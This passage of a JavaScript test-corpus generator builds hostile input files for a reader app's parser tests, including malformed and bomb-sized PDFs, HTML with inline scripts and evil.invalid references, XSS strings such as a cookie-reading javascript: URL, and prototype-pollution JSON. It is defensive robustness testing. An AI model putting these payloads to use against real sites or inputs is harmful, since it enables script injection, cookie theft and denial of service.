add({ id: 'exe-named-txt/doc', file: 'program.txt', path: 'doc', make: () => Uint8Array.from([0x4d, 0x5a, 0x90, 0, 3, 0, 0, 0, ...Array.from({ length: 4000 }, (_, i) => (i * 13) & 0xff)]), mustErr: ['unsupported'] });
add({ id: 'jpeg-named-epub/doc', file: 'photo.epub', path: 'doc', make: () => Uint8Array.from([0xff, 0xd8, 0xff, 0xe0, ...Array.from({ length: 3000 }, (_, i) => (i * 17) & 0xff)]), mustErr: ['unsupported'] });
add({ id: 'zero-byte-pdf/doc', file: 'zero.pdf', path: 'doc', make: () => new Uint8Array(0), mustErr: ['no-text'] });
add({ id: 'zero-byte-epub/book', file: 'zero.epub', path: 'book', make: () => new Uint8Array(0), mustErr: ['no-text'] });
add({ id: 'over-book-limit/book', file: 'toobig.epub', path: 'book', make: () => { const b = new Uint8Array(120 * 1024 * 1024 + 1); b.set([0x50, 0x4b, 3, 4]); return b; }, mustErr: ['too-big'], big: true });

// -- PDF --
add({ id: 'pdf-baseline/doc', file: 'baseline.pdf', path: 'doc', make: goodPdf, mustOk: true });
add({ id: 'pdf-truncated/doc', file: 'truncated.pdf', path: 'doc', make: () => { const p = goodPdf(); return p.subarray(0, Math.floor(p.length * 0.55)); } });
add({ id: 'pdf-broken-xref/doc', file: 'xref.pdf', path: 'doc', make: () => { const s = String.fromCharCode(...goodPdf()); return latin1(s.replace(/startxref\n\d+/, 'startxref\n999999').replace(/xref\n0 \d+/, 'xref\n0 9999')); } });
add({ id: 'pdf-javascript-actions/doc', file: 'script.pdf', path: 'doc', make: pdfWithJavaScript, mustOk: true, notIn: [/__HOSTILE_RAN/, /hostile/i] });
add({ id: 'pdf-five-thousand-and-one-pages/doc', file: 'pages.pdf', path: 'doc', make: () => pdfManyPages(5001), mustErr: ['too-big'] });
add({ id: 'pdf-giant-page/doc', file: 'giant.pdf', path: 'doc', make: pdfGiantPage, mustErr: ['no-text', 'scanned', 'unreadable', 'too-big'] });
add({ id: 'pdf-encrypted/doc', file: 'encrypted.pdf', path: 'doc', make: pdfEncrypted, mustErr: ['password', 'drm', 'unreadable'] });
add({ id: 'pdf-deep-array/doc', file: 'deep.pdf', path: 'doc', make: () => pdfDeepArray(200_000), mustErr: ['unreadable', 'no-text', 'too-big'] });
add({ id: 'pdf-one-megabyte-string/doc', file: 'string.pdf', path: 'doc', make: () => pdfLongString(1_000_000) });
add({ id: 'pdf-stream-bomb/doc', file: 'streambomb.pdf', path: 'doc', make: () => pdfStreamBomb(32 * 1024 * 1024), big: true });
add({ id: 'pdf-garbage/doc', file: 'garbage.pdf', path: 'doc', make: () => latin1(`%PDF-1.7\n${'\u0001\u00ff garbage 1 0 obj << /\n'.repeat(5000)}`), mustErr: ['unreadable', 'no-text'] });

// -- web article HTML (the same path a shared link takes after the fetch) --
const html = (body, head = '') => enc(`<!doctype html><html><head><title>Hostile page</title>${head}</head><body>${body}</body></html>`);
add({ id: 'html-active-content/html', file: 'active.html', path: 'html', make: () => html(`<article><h1>Headline</h1><p onclick="${SCRIPT_SENTINEL}">The article text is long enough to be an article. ${repeatStr(SENTENCE, 8)}</p><script>${SCRIPT_SENTINEL}</script><img src="http://evil.invalid/t.png" onerror="${SCRIPT_SENTINEL}"><iframe src="http://evil.invalid/f"></iframe><a href="javascript:${SCRIPT_SENTINEL}">x</a></article>`, `<meta http-equiv="refresh" content="0;url=http://evil.invalid/"><link rel="stylesheet" href="http://evil.invalid/a.css">`), mustOk: true, notIn: [/__HOSTILE_RAN/, /evil\.invalid/] });
add({ id: 'html-deep-nesting/html', file: 'deep.html', path: 'html', make: () => html(`${'<div>'.repeat(100_000)}${repeatStr(SENTENCE, 10)}${'</div>'.repeat(100_000)}`), maxChars: 2_100_000 });
add({ id: 'html-huge-paragraph/html', file: 'huge.html', path: 'html', make: () => html(`<p>${repeatStr(SENTENCE, 60_000)}</p>`), maxChars: 2_100_000 });
add({ id: 'html-one-megabyte-word/html', file: 'word.html', path: 'html', make: () => html(`<p>${repeatStr(SENTENCE, 8)} ${'x'.repeat(1_000_000)} ${repeatStr(SENTENCE, 8)}</p>`), maxChars: 2_100_000 });
add({ id: 'html-over-the-limit/html', file: 'toobig.html', path: 'html', make: () => html(`<p>${'x '.repeat(4_100_000)}</p>`), mustErr: ['too-big'], big: true });
add({ id: 'html-control-and-bidi/html', file: 'control.html', path: 'html', make: () => html(`<p>${repeatStr('Visible \u0000text \u202Ewith \u0007marks. ', 40)}</p>`), notIn: [/[\u0000-\u0008\u202a-\u202e]/] });
add({ id: 'html-entity-flood/html', file: 'entities.html', path: 'html', make: () => html(`<p>${repeatStr('&amp;&lt;&gt;&#x41;&#65;', 200_000)} ${repeatStr(SENTENCE, 5)}</p>`), maxChars: 2_100_000 });

// -- backups --
const BK = (id, make, o = {}) => add({ id: `${id}/backup`, file: `${id}.json`, path: 'backup', make, ...o });
BK('backup-baseline', () => backup({ history: [goodItem()] }), { mustOk: true });
BK('backup-script-in-text', () => backup({ history: [goodItem({ title: '<img src=x onerror=alert(1)>', source: '<script>alert(1)</script>', blocks: [{ id: 0, type: 'paragraph', text: '<b onmouseover=alert(1)>x</b> text' }] })] }), { mustOk: true });
BK('backup-javascript-url', () => backup({ history: [goodItem({ id: 'url:x', kind: 'url', url: 'javascript:alert(document.cookie)' })] }), { mustOk: true });
BK('backup-prototype-keys', () => enc('{"app":"lector","format":1,"__proto__":{"polluted":true},"constructor":{"prototype":{"polluted":true}},"prefs":{"__proto__":{"polluted":true},"speeds":{"__proto__":{"polluted":true}}},"history":[{"id":"a","kind":"text","blocks":[{"text":"hi there","__proto__":{"polluted":true}}],"__proto__":{"polluted":true}}],"notes":[]}'), { mustOk: true });
BK('backup-bad-prefs', () => backup({ prefs: { size: 1e9, spacing: -5, background: '<script>x</script>', font: 'x; } body { display:none', engine: 'evil', voiceURI: 'x'.repeat(100_000), speed: 'fast', packs: { general: 'yes' }, letterSpacing: Infinity, skipBy: { back: 1e9 } } }), { mustOk: true });
BK('backup-three-hundred-thousand-blocks', () => backup({ history: [goodItem({ blocks: Array.from({ length: 300_000 }, (_, i) => ({ id: i, type: 'paragraph', text: `Block ${i}.` })) })] }), { mustOk: true });
BK('backup-notes-bomb', () => backup({ history: [goodItem({ notes: { scanPages: Array.from({ length: 200_000 }, (_, i) => i + 1), ocrPages: ['x', { a: 1 }, -1], setAside: { references: 1e300, evil: 'y'.repeat(1000) }, junk: { deep: 'y'.repeat(1_000_000) } } })] }), { mustOk: true });
BK('backup-six-thousand-items', () => backup({ history: Array.from({ length: 6000 }, (_, i) => goodItem({ id: `text:${i}`, blocks: [{ id: 0, type: 'paragraph', text: `Item ${i} has some text.` }] })) }), { mustOk: true, big: true });
BK('backup-huge-ids', () => backup({ history: [goodItem({ id: 'x'.repeat(100_000) })], notes: [{ id: 'n', itemKey: 'k'.repeat(100_000), type: 'bookmark' }] }), { mustOk: true });
BK('backup-deep-json', () => enc(`{"app":"lector","format":1,"history":${'['.repeat(200_000)}${']'.repeat(200_000)}}`), {});
BK('backup-not-json', () => enc('PK\u0003\u0004 not json at all'), { mustErr: ['bad-file'] });
BK('backup-wrong-app', () => enc('{"app":"other","format":1}'), { mustErr: ['not-backup'] });
BK('backup-future-format', () => enc('{"app":"lector","format":99}'), { mustErr: ['unknown-version'] });
BK('backup-empty-file', () => new Uint8Array(0), { mustErr: ['bad-file'] });

/** The entries of a zip as an object, so one part can be swapped (helper for the cases above). */
function unzipLike(zip) {
  return unzipSync(zip);
}

// ---- CLI: write the corpus to disk ---------------------------------------------------------------
const isMain = process.argv[1] && import.meta.url === pathToFileURL(process.argv[1]).href;
if (isMain) {
  const withBig = process.argv.includes('--big');
  mkdirSync(OUT_DIR, { recursive: true });
  let n = 0;
  let bytes = 0;
  for (const c of CASES) {
    if (c.big && !withBig) continue;
    const data = c.make();
    writeFileSync(join(OUT_DIR, `${c.id.replace(/\//g, '--')}--${c.file}`), data);
    n += 1;
    bytes += data.length;
  }
  console.log(`Wrote ${n} hostile files (${(bytes / 1048576).toFixed(1)} MB) to ${OUT_DIR}${withBig ? '' : ' (pass --big for the large ones)'}`);
}
